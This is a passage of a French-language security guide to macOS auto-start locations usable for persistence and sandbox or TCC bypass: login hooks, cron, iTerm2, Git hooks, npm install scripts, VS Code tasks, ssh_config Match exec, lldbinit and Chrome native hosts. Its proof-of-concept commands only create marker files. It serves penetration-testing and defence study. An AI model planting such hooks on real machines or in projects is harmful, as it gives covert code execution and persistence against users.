Ces chemins font référence aux anciens bundles `.qlgenerator` ; [le guide d’architecture Quick Look d’Apple](https://developer.apple.com/library/archive/documentation/UserExperience/Conceptual/Quicklook_Programming_Guide/Articles/QLArchitecture.html) documente l’ordre de recherche et les types de fichiers correspondants. Les **extensions d’app** Quick Look actuelles sont intégrées à une app et suivent des règles d’enregistrement et d’exécution différentes. La présence d’un générateur ne prouve pas qu’il est sélectionné comme type ni que son code s’exécute dans le Finder lui-même. L’ancien mécanisme de génération a été examiné à partir de la documentation et de la présence des répertoires ; aucun générateur n’a été installé ni chargé sur le Mac étudié.

### <span class="translation-source-anchor" id="loginlogout-hooks"></span>~~Hooks de connexion/déconnexion~~

> [!CAUTION]
> Cela n’a pas fonctionné pour moi, ni avec le LoginHook de l’utilisateur ni avec le LogoutHook de root

**Article** : [https://theevilbit.github.io/beyond/beyond_0022/](https://theevilbit.github.io/beyond/beyond_0022/)<sup>[[9]](#references)</sup>

- Utile pour contourner le bac à sable : [✅](https://emojipedia.org/check-mark-button)
- Contournement de TCC : [🔴](https://emojipedia.org/large-red-circle)

#### <span class="translation-source-anchor" id="location-6"></span>Emplacement

- Vous devez pouvoir exécuter quelque chose comme `defaults write com.apple.loginwindow LoginHook /Users/$USER/hook.sh`
  - `Lo`placement dans `~/Library/Preferences/com.apple.loginwindow.plist`

Ils sont obsolètes, mais peuvent être utilisés pour exécuter des commandes lorsqu’un utilisateur se connecte.<sup>[[9]](#references)</sup>

```bash
cat > $HOME/hook.sh << EOF
#!/bin/bash
echo 'My is: \`id\`' > /tmp/login_id.txt
EOF
chmod +x $HOME/hook.sh
defaults write com.apple.loginwindow LoginHook /Users/$USER/hook.sh
defaults write com.apple.loginwindow LogoutHook /Users/$USER/hook.sh
```

Ce paramètre est stocké dans `/Users/$USER/Library/Preferences/com.apple.loginwindow.plist`

```bash
defaults read /Users/$USER/Library/Preferences/com.apple.loginwindow.plist
{
    LoginHook = "/Users/username/hook.sh";
    LogoutHook = "/Users/username/hook.sh";
    MiniBuddyLaunch = 0;
    TALLogoutReason = "Shut Down";
    TALLogoutSavesState = 0;
    oneTimeSSMigrationComplete = 1;
}
```

Pour le supprimer :

```bash
defaults delete com.apple.loginwindow LoginHook
defaults delete com.apple.loginwindow LogoutHook
```

Celui de l’utilisateur root est stocké dans **`/private/var/root/Library/Preferences/com.apple.loginwindow.plist`**

## <span class="translation-source-anchor" id="conditional-sandbox-bypass"></span>Contournement conditionnel du bac à sable

> [!TIP]
> Vous trouverez ici des emplacements de démarrage utiles pour le **contournement du bac à sable** , qui permettent d’exécuter simplement quelque chose en **l’écrivant dans un fichier** et en **comptant sur des conditions peu courantes** , comme certains **programmes installés, des actions d’un utilisateur « peu courant »** ou des environnements particuliers.

### Cron

**Article** : [https://theevilbit.github.io/beyond/beyond_0004/](https://theevilbit.github.io/beyond/beyond_0004/)<sup>[[10]](#references)</sup>

- Utile pour contourner le bac à sable : [✅](https://emojipedia.org/check-mark-button)
  - Cependant, vous devez pouvoir exécuter le binaire `crontab`
  - Ou être root
- Contournement de TCC : [🔴](https://emojipedia.org/large-red-circle)

#### <span class="translation-source-anchor" id="location-7"></span>Emplacement

- **`/usr/lib/cron/tabs/`**
  - L’accès direct en écriture nécessite les privilèges root. Ils ne sont pas nécessaires si vous pouvez exécuter `crontab <file>`
  - **Déclencheur** : le calendrier du crontab installé. `at` et `periodic` sont des mécanismes distincts décrits ci-dessous.

#### <span class="translation-source-anchor" id="description--exploitation-7"></span>Description et exploitation

Lister les tâches cron de l’**utilisateur actuel** avec :

```bash
crontab -l
```

Le fichier plist launchd du démon cron du système comporte une entrée `QueueDirectories` pour `/usr/lib/cron/tabs` ; c’est là que sont conservés les crontabs des utilisateurs installés. L’inspection des crontabs d’autres utilisateurs nécessite les droits root :

```bash
plutil -p /System/Library/LaunchDaemons/com.vix.cron.plist
ls -ld /usr/lib/cron/tabs
```

Dans un compte jetable, une entrée cron utilisateur contenant uniquement un marqueur peut être installée avec `crontab`, puis supprimée après observation. L’exécution de `crontab <file>` **remplace l’intégralité du crontab existant du compte** ; enregistrez-le et restaurez-le si le compte n’est pas jetable :<sup>[[10]](#references)</sup>

```bash
lab=$(mktemp -d)
had_original=0
if crontab -l > "$lab/original" 2>/dev/null; then had_original=1; fi
cleanup_cron_poc() {
  if [ "$had_original" -eq 1 ]; then crontab "$lab/original"; else crontab -r; fi
  rm -r "$lab"
}
trap cleanup_cron_poc EXIT
printf '* * * * * /usr/bin/touch %s/ran\n' "$lab" > "$lab/new"
crontab "$lab/new"
sleep 65
test -e "$lab/ran" && echo 'cron fired'
```

### iTerm2

Compte rendu : [https://theevilbit.github.io/beyond/beyond_0002/](https://theevilbit.github.io/beyond/beyond_0002/)<sup>[[11]](#references)</sup>

- Utile pour contourner le bac à sable : [✅](https://emojipedia.org/check-mark-button)
- Contournement de TCC : [✅](https://emojipedia.org/check-mark-button)
  - iTerm2 avait l’habitude d’accorder des autorisations TCC

#### <span class="translation-source-anchor" id="locations-2"></span>Emplacements

- **`~/Library/Application Support/iTerm2/Scripts/AutoLaunch`**
  - **Déclencheur** : démarrer iTerm2 avec un script d’API Python admissible dans ce dossier
- **`~/Library/Application Support/iTerm2/Scripts/AutoLaunch.scpt`**
  - **Déclencheur** : démarrer iTerm2 ; le crochet de démarrage AppleScript est documenté séparément
- **`~/Library/Preferences/com.googlecode.iterm2.plist`**
  - **Déclencheur** : créer une session avec le profil dont la commande ou le texte initial invoque la charge utile

#### <span class="translation-source-anchor" id="description--exploitation-8"></span>Description et exploitation

Le [guide actuel de l’API Python d’iTerm2](https://iterm2.com/python-api/tutorial/running.html#auto-run-scripts) documente les scripts **Python** exécutés automatiquement dans `~/Library/Application Support/iTerm2/Scripts/AutoLaunch`. Il n’établit pas qu’un fichier exécutable arbitraire `.sh` situé dans ce dossier soit exécuté. Pour un compte jetable, enregistrez ceci sous `~/Library/Application Support/iTerm2/Scripts/AutoLaunch/ht-marker.py` :

```python
import iterm2
from pathlib import Path

async def main(connection):
    Path('/tmp/ht-iterm-autolaunch-marker').touch()

iterm2.run_until_complete(main)
```

Le [guide actuel d’AppleScript pour iTerm2](https://iterm2.com/documentation-scripting.html) documente séparément `~/Library/Application Support/iTerm2/Scripts/AutoLaunch.scpt`, avec un emplacement de repli hérité, `~/Library/Application Support/iTerm/Scripts/AutoLaunch.scpt`, si le dossier moderne n’existe pas. Voici un AppleScript contenant uniquement un marqueur :

```applescript
do shell script "touch /tmp/iterm2-autolaunchscpt"
```

Ces exemples de scripts ont été vérifiés par rapport à la documentation d’iTerm2, mais n’ont pas été exécutés dans la session de bureau active. Après les tests dans un compte jetable, supprimez le script de test ainsi que `/tmp/ht-iterm-autolaunch-marker` ou `/tmp/iterm2-autolaunchscpt`, selon le cas.

Les préférences d’iTerm2 situées dans **`~/Library/Preferences/com.googlecode.iterm2.plist`** peuvent spécifier une commande de profil ou un texte initial. Ce dernier est saisi dans une session ; son exécution dépend de son interprétation par un shell. La [documentation des profils d’iTerm2](https://iterm2.com/documentation-preferences-profiles-general.html) décrit la commande exécutée lors de la création d’une nouvelle session avec ce profil.

Ce réglage peut être configuré dans les paramètres d’iTerm2 :

<figure><img src="../images/image (37).png" alt="" width="563"><figcaption></figcaption></figure>

Et la commande apparaît dans les préférences :

```bash
plutil -p com.googlecode.iterm2.plist
{
  [...]
  "New Bookmarks" => [
    0 => {
      [...]
      "Initial Text" => "touch /tmp/iterm-start-command"
```

Pour effectuer une évaluation en toute sécurité, inspectez le profil choisi dans les réglages d’iTerm2 ou consultez une copie de son fichier de préférences. Modifier `Initial Text` dans un profil actif affecterait les sessions d’un utilisateur ; aucune préférence n’a donc été modifiée sur le Mac de recherche.

### xbar

Compte rendu : [https://theevilbit.github.io/beyond/beyond_0007/](https://theevilbit.github.io/beyond/beyond_0007/)<sup>[[12]](#references)</sup>

- Utile pour contourner le bac à sable : [✅](https://emojipedia.org/check-mark-button)
  - Mais xbar doit être installé
- Contournement de TCC : [✅](https://emojipedia.org/check-mark-button)
  - L’application demande des autorisations d’accessibilité

#### <span class="translation-source-anchor" id="location-8"></span>Emplacement

- **`~/Library/Application\ Support/xbar/plugins/`**
  - **Déclencheur** : dès que xbar est exécuté

#### Description

Si le programme populaire [**xbar**](https://github.com/matryer/xbar) est installé, il est possible d’écrire un script shell dans **`~/Library/Application\ Support/xbar/plugins/`** qui sera exécuté au démarrage de xbar :<sup>[[12]](#references)</sup>

```bash
cat > "$HOME/Library/Application Support/xbar/plugins/a.sh" << EOF
#!/bin/bash
touch /tmp/xbar
EOF
chmod +x "$HOME/Library/Application Support/xbar/plugins/a.sh"
```

### Hammerspoon

**Compte rendu** : [https://theevilbit.github.io/beyond/beyond_0008/](https://theevilbit.github.io/beyond/beyond_0008/)<sup>[[13]](#references)</sup>

- Utile pour contourner le bac à sable : [✅](https://emojipedia.org/check-mark-button)
  - Mais Hammerspoon doit être installé
- Contournement de TCC : [✅](https://emojipedia.org/check-mark-button)
  - L’application demande des autorisations d’accessibilité

#### <span class="translation-source-anchor" id="location-9"></span>Emplacement

- **`~/.hammerspoon/init.lua`**
  - **Déclencheur** : dès que Hammerspoon est exécuté

#### Description

[**Hammerspoon**](https://github.com/Hammerspoon/hammerspoon) est une plateforme d’automatisation pour **macOS**, qui s’appuie sur le **langage de script LUA** . Il prend notamment en charge l’intégration de code AppleScript complet et l’exécution de scripts shell, ce qui améliore considérablement ses capacités de script.<sup>[[13]](#references)</sup>

L’application recherche un seul fichier, `~/.hammerspoon/init.lua`, et exécute le script au démarrage.

```bash
mkdir -p "$HOME/.hammerspoon"
cat > "$HOME/.hammerspoon/init.lua" << EOF
hs.execute("/Applications/iTerm.app/Contents/MacOS/iTerm2")
EOF
```

### BetterTouchTool

- Utile pour contourner le bac à sable : [✅](https://emojipedia.org/check-mark-button)
  - Mais BetterTouchTool doit être installé
- Contournement de TCC : [✅](https://emojipedia.org/check-mark-button)
  - L’application demande les autorisations Automatisation-Raccourcis et Accessibilité

#### <span class="translation-source-anchor" id="location-10"></span>Emplacement

- Un fichier de script **déjà référencé** par un préréglage BetterTouchTool activé, ou la configuration de ce préréglage sous `~/Library/Application Support/BetterTouchTool/`. Le chemin exact du script dépend de la configuration du préréglage.

[La référence des actions de BetterTouchTool](https://docs.folivora.ai/docs/actions/action-definitions/) décrit les actions de script shell et de commande en arrière-plan. L’événement configuré au clavier, à la souris, au toucher, par un widget ou autre doit se produire lorsque le préréglage concerné est actif ; [son guide des déclencheurs](https://docs.folivora.ai/docs/configuration/new-trigger/) présente cette association. Un fichier quelconque dans le répertoire de prise en charge de l’application ne constitue pas un déclencheur. Une action déjà configurée qui charge un script externe modifiable constitue une cible d’écriture-vers-exécution plus restreinte. Le code s’exécute avec le compte de l’utilisateur de BetterTouchTool, sous réserve des autorisations macOS qui lui sont effectivement accordées. BetterTouchTool était absent de `/Applications` sur le Mac de recherche ; aucun préréglage n’a donc été modifié ni exécuté localement.

### Alfred

- Utile pour contourner le bac à sable : [✅](https://emojipedia.org/check-mark-button)
  - Mais Alfred doit être installé
- Contournement de TCC : [✅](https://emojipedia.org/check-mark-button)
  - L’application demande les autorisations Automatisation, Accessibilité et même Accès complet au disque

#### <span class="translation-source-anchor" id="location-11"></span>Emplacement

- Un script ou fichier **déjà référencé** par un flux de travail Alfred installé, ou ce flux de travail dans le répertoire `Alfred.alfredpreferences` configuré par l’utilisateur. Le répertoire des préférences peut être synchronisé et son chemin n’est pas universel.

[Le guide des flux de travail d’Alfred](https://www.alfredapp.com/help/workflows/) décrit le prérequis Powerpack et l’installation via son interface utilisateur. Le raccourci clavier, le mot-clé ou tout autre déclencheur configuré d’un flux de travail installé doit être activé ; [l’exemple de raccourci clavier d’Alfred](https://www.alfredapp.com/help/workflows/triggers/hotkey/creating-a-hotkey-workflow/) montre une action de script. [La référence de l’environnement d’Alfred](https://www.alfredapp.com/help/workflows/script-environment-variables/) expose le chemin des préférences sélectionné sous `alfred_preferences`. Déposer un fichier de flux de travail non enregistré dans un répertoire quelconque ne prouve pas qu’il sera installé ou exécuté. Le code s’exécute avec le compte Alfred connecté et ses autorisations macOS réelles. Alfred étant absent de `/Applications` sur le Mac de recherche, cette méthode a été évaluée uniquement à partir de la documentation.

### <span class="translation-source-anchor" id="raycast-script-commands-and-extension-refresh"></span>Commandes de script Raycast et actualisation des extensions

- **Emplacement d’écriture :** Un script exécutable dans un répertoire **déjà ajouté** sous Réglages Raycast → Script Commands. Raycast ne parcourt pas les répertoires nouvellement créés de manière arbitraire. Le [guide Raycast sur les commandes de script](https://manual.raycast.com/script-commands) explique comment enregistrer un répertoire.
- **Déclenchement et identité :** L’utilisateur lance la commande indexée, un raccourci configuré ou une solution de repli la lance, ou Raycast actualise un script `inline` selon son paramètre `@raycast.refreshTime`. Le script s’exécute via son interpréteur avec le compte Raycast connecté. La [référence des métadonnées en amont](https://github.com/raycast/script-commands#metadata) limite l’actualisation automatique aux commandes intégrées, et le [manifeste des extensions Raycast](https://github.com/raycast/extensions/blob/main/docs/information/manifest.md) prend séparément en charge un `interval` pour les commandes d’extension installées `no-view` ou `menu-bar`. Le simple ajout d’une commande de script ordinaire ne la programme pas.

Pour un compte jetable disposant d’un répertoire de scripts enregistré, voici un script intégré qui se contente de créer un marqueur :

```bash
#!/bin/bash
# @raycast.schemaVersion 1
# @raycast.title Auto-start marker
# @raycast.mode inline
# @raycast.refreshTime 1m
/usr/bin/touch /tmp/ht-raycast-refresh-marker
echo ready
```

Enregistrez-le dans le répertoire enregistré, rendez-le exécutable et laissez Raycast l’actualiser. Supprimez ensuite ce fichier et `/tmp/ht-raycast-refresh-marker`. Raycast étant introuvable sous son nom habituel dans `/Applications` sur le Mac de recherche, cette méthode s’appuie sur la documentation et n’a pas été exécutée localement. Les autorisations d’accessibilité, d’automatisation et d’accès aux fichiers restent soumises aux demandes d’autorisation de macOS.

### <span class="translation-source-anchor" id="visual-studio-code-automatic-workspace-tasks"></span>Tâches automatiques d’espace de travail de Visual Studio Code

- **Emplacement d’écriture :** `.vscode/tasks.json`, dans un espace de travail que l’utilisateur ouvrira.
- **Déclenchement :** À l’ouverture de cet espace de travail dans VS Code, mais uniquement si le dossier est approuvé **et** si l’exécution automatique des tâches a été autorisée. Un espace de travail non approuvé n’exécute jamais de tâches automatiques ; par défaut, un message demande confirmation à l’utilisateur avant la première exécution automatique. La [documentation sur les tâches VS Code](https://code.visualstudio.com/docs/debugtest/tasks#_run-behavior) et la [documentation sur la confiance des espaces de travail](https://code.visualstudio.com/docs/editing/workspaces/workspace-trust) décrivent ces deux conditions.
- **Identité d’exécution :** Le compte de l’utilisateur VS Code, via le processus de tâche configuré. Il s’agit d’une exécution propre à l’application, et non d’une persistance à la connexion.

Dans un **espace de travail neuf et jetable**, placez cette tâche qui se contente de créer un marqueur dans `.vscode/tasks.json` :

```json
{
  "version": "2.0.0",
  "tasks": [
    {
      "label": "autostart-marker",
      "type": "process",
      "command": "/usr/bin/touch",
      "args": ["${workspaceFolder}/.autostart-task-ran"],
      "problemMatcher": [],
      "runOptions": { "runOn": "folderOpen" }
    }
  ]
}
```

Après avoir ouvert l’espace de travail approuvé et autorisé les tâches automatiques, vérifiez la présence de `.autostart-task-ran`. Supprimez l’entrée de tâche et le marqueur pour nettoyer. **Cette méthode a été vérifiée à l’aide de la documentation Microsoft et de l’installation de VS Code 1.139.1 ; elle n’a pas été exécutée dans la session de bureau active.**

### <span class="translation-source-anchor" id="chrome-native-messaging-hosts"></span>Hôtes de messagerie native de Chrome

- **Emplacement d’écriture :** `~/Library/Application Support/Google/Chrome/NativeMessagingHosts/<host-name>.json` pour l’utilisateur actuel, ou `/Library/Google/Chrome/NativeMessagingHosts/<host-name>.json` pour tous les utilisateurs (écriture nécessitant des droits d’administrateur). Chromium et Chrome for Testing utilisent des répertoires différents ; consultez [le tableau des chemins actuels de Chrome](https://developer.chrome.com/docs/extensions/develop/concepts/native-messaging#native-messaging-host-location).
- **Déclencheur :** Une extension Chrome installée disposant de l’autorisation `nativeMessaging` appelle `chrome.runtime.connectNative()` ou `chrome.runtime.sendNativeMessage()` en utilisant le nom d’hôte exact du manifeste. Chrome démarre alors l’exécutable hôte. Ouvrir Chrome seul n’exécute pas un nouvel hôte natif arbitraire ; créer un manifeste sans extension appelante ne fait rien. [Le guide de messagerie native de Chrome](https://developer.chrome.com/docs/extensions/develop/concepts/native-messaging) décrit cette négociation.
- **Identité d’exécution :** Le compte utilisateur de Chrome. Le manifeste doit indiquer un chemin absolu vers l’exécutable et autoriser explicitement l’origine de l’extension appelante.

Dans un compte de navigateur jetable doté d’une extension de test, la paire de fichiers suivante illustre le lien entre l’écriture et l’exécution. Le nom de fichier du manifeste doit correspondre à sa valeur `name`, et `TEST_EXTENSION_ID` doit être remplacé par l’identifiant réel de cette extension :

```json
{
  "name": "org.hacktricks.marker",
  "description": "Native messaging marker test",
  "path": "/absolute/path/to/ht-native-host.sh",
  "type": "stdio",
  "allowed_origins": ["chrome-extension://TEST_EXTENSION_ID/"]
}
```

Enregistrez ce JSON sous `~/Library/Application Support/Google/Chrome/NativeMessagingHosts/org.hacktricks.marker.json`. L’exécutable de test minimal situé au chemin `path` du manifeste peut contenir :

```sh
#!/bin/sh
/usr/bin/touch "$HOME/Library/Caches/ht-native-host-ran"
exit 0
```

Une fois que l’extension de test a appelé `chrome.runtime.sendNativeMessage('org.hacktricks.marker', {ping: 1})` depuis son service worker ou sa page d’extension, le marqueur prouve que l’hôte a démarré. Cet hôte minimal n’implémente pas le protocole de réponse de Chrome à préfixe de longueur ; l’extension peut donc signaler une erreur de messagerie après l’écriture du marqueur. Pour nettoyer, supprimez le manifeste de test, l’hôte et le marqueur. Sous macOS 26.5.2, l’application Chrome et les deux répertoires de manifestes étaient présents ; **le profil Chrome actif n’a été ni modifié ni utilisé**.

### <span class="translation-source-anchor" id="karabiner-elements-key-event-commands"></span>Commandes d’événements de touche de Karabiner-Elements

- **Cible d’écriture :** `~/.config/karabiner/karabiner.json` dans un compte où Karabiner-Elements est installé et en cours d’exécution. [Le guide de Karabiner sur l’emplacement des fichiers](https://karabiner-elements.pqrs.org/docs/json/location/) indique que l’application surveille ce fichier et le recharge après une écriture. Les fichiers JSON dans `assets/complex_modifications` sont uniquement des préréglages importables ; le simple fait d’en écrire un à cet emplacement n’active aucune règle.
- **Déclencheur :** L’événement de touche configuré une fois la règle activée. La [référence de `to.shell_command`](https://karabiner-elements.pqrs.org/docs/json/complex-modifications-manipulator-definition/to/shell-command/) décrit l’exécution de commandes. Il ne s’agit pas d’une exécution de code à la connexion ni à chaque écriture de fichier.
- **Identité d’exécution :** L’utilisateur connecté qui exécute le processus utilisateur de Karabiner. Les autorisations qui lui sont accordées et tout accès TCC dépendent de l’application et de sa version.

Dans un compte de test jetable, ajoutez cet objet de règle au tableau `complex_modifications.rules` du profil sélectionné dans `karabiner.json`, en conservant le reste de ce profil. Appuyez sur F18 pour créer un marqueur sans danger, puis supprimez cette règle et le marqueur. Le choix de F18 évite de remplacer une touche de frappe ordinaire :

```json
{
  "description": "Write a marker on F18",
  "manipulators": [
    {
      "type": "basic",
      "from": { "key_code": "f18" },
      "to": [
        { "shell_command": "/usr/bin/touch /tmp/ht-karabiner-f18" }
      ]
    }
  ]
}
```

Karabiner-Elements n’était pas installé dans `/Applications` sur la machine de test macOS 26.5.2 ; il s’agit donc d’une preuve de concept étayée par la documentation, et non d’un résultat d’exécution locale.

### <span class="translation-source-anchor" id="git-hooks-in-a-local-repository"></span>Hooks Git dans un dépôt local

- **Cible d’écriture :** Un hook exécutable, tel que `<repo>/.git/hooks/post-checkout`. Si `core.hooksPath` a déjà été défini, utilisez plutôt le répertoire configuré. Un hook validé comme fichier source ordinaire suivi par Git n’est pas automatiquement installé dans un clone.
- **Déclencheur :** L’opération Git correspondante. Par exemple, `post-checkout` s’exécute après `git checkout` ou `git switch`, et peut également s’exécuter après un clonage ou la création d’un worktree. [La référence des hooks Git](https://git-scm.com/docs/githooks) répertorie les événements et l’exigence du bit exécutable ; [`core.hooksPath`](https://git-scm.com/docs/git-config#Documentation/git-config.txt-corehooksPath) modifie le répertoire de recherche.
- **Identité d’exécution :** Le compte qui exécute Git. Le hook ne peut s’exécuter que si le répertoire de hooks effectif du dépôt est accessible en écriture par l’acteur et si l’utilisateur effectue ensuite l’opération Git correspondante.

Cette preuve de concept qui se contente de créer un marqueur crée un dépôt entièrement jetable, installe un hook et change de branche. Elle a été exécutée avec succès avec Apple Git 2.50.1 sous macOS 26.5.2 :

```bash
lab=$(mktemp -d)
git -C "$lab" init -q
git -C "$lab" -c user.name=Test -c user.email=test@example.invalid \
  commit --allow-empty -qm baseline
cat > "$lab/.git/hooks/post-checkout" <<EOF
#!/bin/sh
/usr/bin/touch "$lab/ran"
EOF
chmod 700 "$lab/.git/hooks/post-checkout"
git -C "$lab" checkout -qb probe
test -e "$lab/ran" && echo 'post-checkout fired'
rm -r "$lab"
```

### <span class="translation-source-anchor" id="npm-lifecycle-scripts-in-a-project"></span>Scripts de cycle de vie npm dans un projet

- **Cible d’écriture :** la map `scripts` du fichier `package.json` d’un projet modifiable, ou d’un package de dépendance installé dont l’utilisateur exécutera le script de cycle de vie. Il s’agit d’un hook de workflow de développement, pas d’une exécution à l’ouverture d’un répertoire.
- **Déclenchement et identité :** une commande ultérieure `npm install` ou `npm ci`, avec les scripts de cycle de vie autorisés, exécute `preinstall`, `install` et `postinstall` sous l’identité de l’utilisateur qui invoque npm. Une commande ordinaire `npm run <name>` exécute également les scripts `pre<name>` et `post<name>` correspondants. La [référence des cycles de vie de npm](https://docs.npmjs.com/cli/v11/using-npm/scripts) répertorie les événements ; [`ignore-scripts`](https://docs.npmjs.com/cli/v11/commands/npm-install#ignore-scripts) peut désactiver les scripts de cycle de vie de l’installation. Les paramètres de version et de stratégie peuvent modifier ce qui est autorisé ; vérifiez donc la version de npm ciblée.

Cette PoC qui se contente d’écrire un marqueur a été exécutée avec npm local dans un répertoire vide jetable. Elle ne télécharge pas de dépendances et ne modifie pas le projet de l’utilisateur :

```bash
lab=$(mktemp -d)
cat > "$lab/package.json" <<'EOF'
{"name":"ht-autostart-marker","version":"1.0.0","private":true,
 "scripts":{"preinstall":"touch marker-preinstall","postinstall":"touch marker-postinstall"}}
EOF
(cd "$lab" && npm install --ignore-scripts=false --no-audit --no-fund --offline)
test -e "$lab/marker-preinstall" && test -e "$lab/marker-postinstall" && echo 'both lifecycle hooks fired'
rm -r "$lab"
```

Cela diffère des fichiers de démarrage de l’interpréteur Python : npm doit effectuer l’action d’installation ou d’exécution concernée, tandis que le code `site` de Python peut être chargé lors d’un lancement ordinaire de l’interpréteur. De même, les cibles génériques de `Makefile` et les définitions de tâches de build nécessitent que l’utilisateur ou un outil déjà configuré invoque la cible ; elles ne constituent pas des voies de démarrage automatique distinctes du système d’exploitation.

### <span class="translation-source-anchor" id="vim-startup-configuration"></span>Configuration de démarrage de Vim

- **Cible d’écriture :** `~/.vimrc` pour l’utilisateur qui lancera Vim (ou un autre fichier de démarrage choisi selon l’ordre d’initialisation de Vim). La [référence de démarrage de Vim](https://vimhelp.org/starting.txt.html) décrit le fichier et les substitutions `VIMINIT`/`EXINIT`.
- **Déclenchement :** un lancement ultérieur ordinaire de Vim qui charge cette configuration. L’option `-u NONE` de Vim contourne le vimrc utilisateur. Il s’agit d’une exécution propre à l’éditeur, et non d’un déclenchement à la connexion au système d’exploitation.
- **Identité d’exécution :** le compte de l’utilisateur de Vim.

La PoC isolée suivante a été exécutée avec `/usr/bin/vim` de macOS ; elle n’écrit pas dans les préférences Vim réelles ni dans des documents ouverts :

```bash
lab=$(mktemp -d)
printf 'call writefile(["ran"], "%s/marker")\n' "$lab" > "$lab/.vimrc"
env -u VIMINIT -u EXINIT HOME="$lab" /usr/bin/vim -c 'qa!' >/dev/null 2>&1
test -e "$lab/marker" && echo 'vimrc fired'
rm -r "$lab"
```

Neovim possède un chemin de configuration utilisateur distinct, `$XDG_CONFIG_HOME/nvim/init.lua` ou `init.vim`, et charge également les scripts de ses répertoires d’exécution `plugin/` selon sa [documentation de démarrage](https://neovim.io/doc/user/starting/). Neovim n’était pas installé sur la machine de test macOS 26.5.2 ; cette variante n’y a donc pas été exécutée.

### <span class="translation-source-anchor" id="ssh-client-configuration-commands"></span>Commandes de configuration du client SSH

- **Cible d’écriture :** `~/.ssh/config`, ou un autre fichier qu’il inclut déjà. Il s’agit d’un fichier de configuration du **client** ; il est distinct du fichier côté serveur `~/.ssh/rc` décrit ci-dessous.
- **Déclenchement :** une invocation de `ssh` correspondant à la configuration. `Match exec` exécute une commande locale pendant que le client évalue sa configuration, même avec `ssh -G`, qui affiche la configuration sans se connecter. `ProxyCommand` s’exécute lorsque le client établit une connexion correspondant à la configuration. `LocalCommand` ne s’exécute qu’après une connexion réussie et nécessite `PermitLocalCommand yes` (la valeur par défaut est `no`). Ces commandes ont des moments d’exécution et des prérequis différents ; la simple écriture d’un fichier ne les exécute pas. Voir la documentation officielle [OpenSSH `ssh_config(5)`](https://github.com/openssh/openssh-portable/blob/master/ssh_config.5).
- **Identité d’exécution :** l’utilisateur local qui lance `ssh`. Un hôte correspondant, un fichier de configuration applicable et toute connexion requise sont nécessaires. `ssh -F` permet de sélectionner un autre fichier de configuration.

Cette PoC qui se contente d’écrire un marqueur a été exécutée avec le client SSH d’Apple sur macOS 26.5.2. `-G` exécute `Match exec` sans établir de connexion réseau ni lire la configuration SSH réelle de l’utilisateur :

```bash
lab=$(mktemp -d)
cat > "$lab/config" <<EOF
Match host example.invalid exec "/usr/bin/touch $lab/marker"
    User nobody
EOF
ssh -G -F "$lab/config" example.invalid >/dev/null
test -e "$lab/marker" && echo 'Match exec fired'
rm -r "$lab"
```

### <span class="translation-source-anchor" id="debugger-initialization-files"></span>Fichiers d’initialisation du débogueur

- **Cible d’écriture :** `~/.lldbinit` ou le fichier spécifique à l’application de priorité supérieure, tel que `~/.lldbinit-lldb`. LLDB en lit un au démarrage du débogueur. Par défaut, un fichier `.lldbinit` dans le répertoire courant n’est **pas** exécuté ; l’utilisateur doit activer `target.load-cwd-lldbinit` ou passer `--local-lldbinit`. Voir le [manuel de LLDB](https://lldb.llvm.org/man/lldb.html).
- **Déclenchement et identité :** l’utilisateur démarre LLDB sans `--no-lldbinit` ; les commandes s’exécutent sous son compte. Le simple fait d’ouvrir un projet ne signifie pas que le fichier `.lldbinit` du projet sera exécuté.

Le test avec marqueurs uniquement suivant a été exécuté avec LLDB sur macOS 26.5.2, dans un répertoire personnel et un répertoire de travail isolés :

```bash
lab=$(mktemp -d)
printf 'script open("%s/marker", "w").write("ran")\n' "$lab" > "$lab/.lldbinit"
(cd "$lab" && HOME="$lab" lldb -b -o quit >/dev/null)
test -e "$lab/marker" && echo 'lldbinit fired'
rm -r "$lab"
```

Pour **GDB**, la [documentation de démarrage en amont](https://sourceware.org/gdb/current/onlinedocs/gdb.html/Startup.html) indique `$HOME/Library/Preferences/gdb/gdbinit`, puis `~/.gdbinit` sur macOS. Un fichier `.gdbinit` dans le répertoire courant est soumis au [chemin sécurisé de chargement automatique](https://sourceware.org/gdb/current/onlinedocs/gdb.html/Auto_002dloading-safe-path.html), et `-nx`/`-nh` empêchent le chargement des fichiers d’initialisation. GDB n’était pas installé sur le Mac de test ; cette variante n’a donc pas été exécutée localement.

### SSHRC

Article : [https://theevilbit.github.io/beyond/beyond_0006/](https://theevilbit.github.io/beyond/beyond_0006/)<sup>[[14]](#references)</sup>

- Utile pour contourner le bac à sable : [✅](https://emojipedia.org/check-mark-button)
  - Mais SSH doit être activé et utilisé
- Contournement de TCC : [✅](https://emojipedia.org/check-mark-button)
  - Utilisation de SSH pour accéder à l’accès complet au disque

#### <span class="translation-source-anchor" id="location-12"></span>Emplacement

- **`~/.ssh/rc`**
  - **Déclencheur** : connexion via SSH
- **`/etc/ssh/sshrc`**
  - Droits root requis
  - **Déclencheur** : connexion via SSH

> [!CAUTION]
> Pour activer SSH, l’accès complet au disque est requis :
>
> ```bash
> sudo systemsetup -setremotelogin on
> ```

#### <span class="translation-source-anchor" id="description--exploitation-9"></span>Description et exploitation

Par défaut, sauf si `PermitUserRC no` est défini dans `/etc/ssh/sshd_config`, lorsqu’un utilisateur **se connecte via SSH** , les scripts **`/etc/ssh/sshrc`** et **`~/.ssh/rc`** sont exécutés.<sup>[[14]](#references)</sup>

### <span class="translation-source-anchor" id="login-items"></span>**Éléments d’ouverture de session**

Article : [https://theevilbit.github.io/beyond/beyond_0003/](https://theevilbit.github.io/beyond/beyond_0003/)<sup>[[15]](#references)</sup>

- Utile pour contourner le bac à sable : [✅](https://emojipedia.org/check-mark-button)
  - Mais vous devez exécuter `osascript` avec des arguments
- Contournement de TCC : [🔴](https://emojipedia.org/large-red-circle)

#### <span class="translation-source-anchor" id="locations-3"></span>Emplacements

- **Application auxiliaire enregistrée comme élément d’ouverture de session :** `<MainApp>.app/Contents/Library/LoginItems/<Helper>.app` (emplacement courant dans une application groupée).
  - **Déclenchement :** L’enregistrement peut démarrer immédiatement l’application auxiliaire ; elle démarrera ensuite lors des prochaines ouvertures de session de l’utilisateur, sous réserve d’approbation.
- **Agent/démon groupé enregistré :** `<MainApp>.app/Contents/Library/LaunchAgents/<name>.plist` ou `Contents/Library/LaunchDaemons/<name>.plist`.
  - **Déclenchement :** Un agent approuvé peut démarrer lors de son enregistrement et aux ouvertures de session ultérieures ; un démon approuvé démarre au démarrage. Un démon nécessite l’approbation d’un administrateur.

#### Description

